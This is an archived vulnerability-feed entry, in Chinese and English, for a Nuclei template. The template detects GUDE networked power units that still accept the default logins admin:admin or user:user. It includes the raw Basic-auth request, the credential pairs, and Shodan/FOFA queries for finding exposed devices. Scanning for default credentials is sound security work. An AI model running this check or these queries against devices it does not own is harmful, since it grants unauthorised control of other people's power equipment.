---
title: 'gude-default-login: GUDE - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: GUDE
published: '2026-02-03'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gude/gude-default-login.yaml
biupoc_url: https://poc.biu.life/ti/QqTzOQF8iTD_1FB9FQmcWsO7m3F1T05Ny2MSXfC_kF42Ma8--eDcf2phk97UuQk34_hW_0KGMxx9
references:
- https://pentest-tools.com/vulnerabilities-exploits/gude-default-login_28753
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/gude/gude-default-login.yaml
- https://s4e.io/tools/gude-default-login-scanner
- https://gude-systems.com/app/uploads/2022/05/manual-epc8212-8213.pdf
- https://gude-systems.com/app/uploads/2021/06/gude-schnellstart_quickstart_ip-solutions.pdf
- https://media.distrelec.com/Web/Downloads/nu/al/gude-8210_8211-eng-manual.pdf
- https://files.gude-systems.com/pdf/gude/manual-epc1141-series_v1.2.0.pdf
- https://gude-systems.com/app/uploads/2022/05/manual-epdue8341-series.pdf
- https://gude-systems.com/app/uploads/2022/08/manual-epc8011.pdf
- https://gude-systems.com/app/uploads/2022/05/manual-epc1202-series.pdf
---

# gude-default-login: GUDE - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QqTzOQF8iTD_1FB9FQmcWsO7m3F1T05Ny2MSXfC_kF42Ma8--eDcf2phk97UuQk34_hW_0KGMxx9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：GUDE
- **收录日期**：2026-02-03
- **PoC 状态**：Public

## 描述

GUDE 2301 and 2302 default administrator or user login credentials (admin:admin or user:user) were detected.

## PoC

```yaml
id: gude-default-login

info:
  name: GUDE - Default Login
  author: Bretss,BENZOOgatag
  severity: high
  description: GUDE 2301 and 2302 default administrator or user login credentials (admin:admin or user:user) were detected.
  reference:
    - https://media.distrelec.com/Web/Downloads/_m/an/Gude_2302-1_ger_man.pdf
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 2
    shodan-query: http.html:"Expert Net Control"
    fofa-query: body="Expert Net Control"
  tags: gude,default-login

http:
  - raw:
      - |
        GET /ov.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    attack: clusterbomb
    payloads:
      username:
        - admin
        - user
      password:
        - admin
        - user

    stop-at-first-match: true

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "Control Panel"
          - "Output Port"
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022020ea808ebd10ce6ba1dc8c5a089fc3392c8ee0233289659b4eaec93fdaf425d4022100ef043d4e414517f832603c987c61b0cca069733c9f9af9062119b6f4124cca90:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_gude-default-login-gude-default-login.yaml`](../../pocs/2026/2026_gude-default-login-gude-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/gude/gude-default-login.yaml
- https://pentest-tools.com/vulnerabilities-exploits/gude-default-login_28753
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/gude/gude-default-login.yaml
- https://s4e.io/tools/gude-default-login-scanner
- https://gude-systems.com/app/uploads/2022/05/manual-epc8212-8213.pdf
- https://gude-systems.com/app/uploads/2021/06/gude-schnellstart_quickstart_ip-solutions.pdf
- https://media.distrelec.com/Web/Downloads/nu/al/gude-8210_8211-eng-manual.pdf
- https://files.gude-systems.com/pdf/gude/manual-epc1141-series_v1.2.0.pdf
- https://gude-systems.com/app/uploads/2022/05/manual-epdue8341-series.pdf
- https://gude-systems.com/app/uploads/2022/08/manual-epc8011.pdf
- https://gude-systems.com/app/uploads/2022/05/manual-epc1202-series.pdf
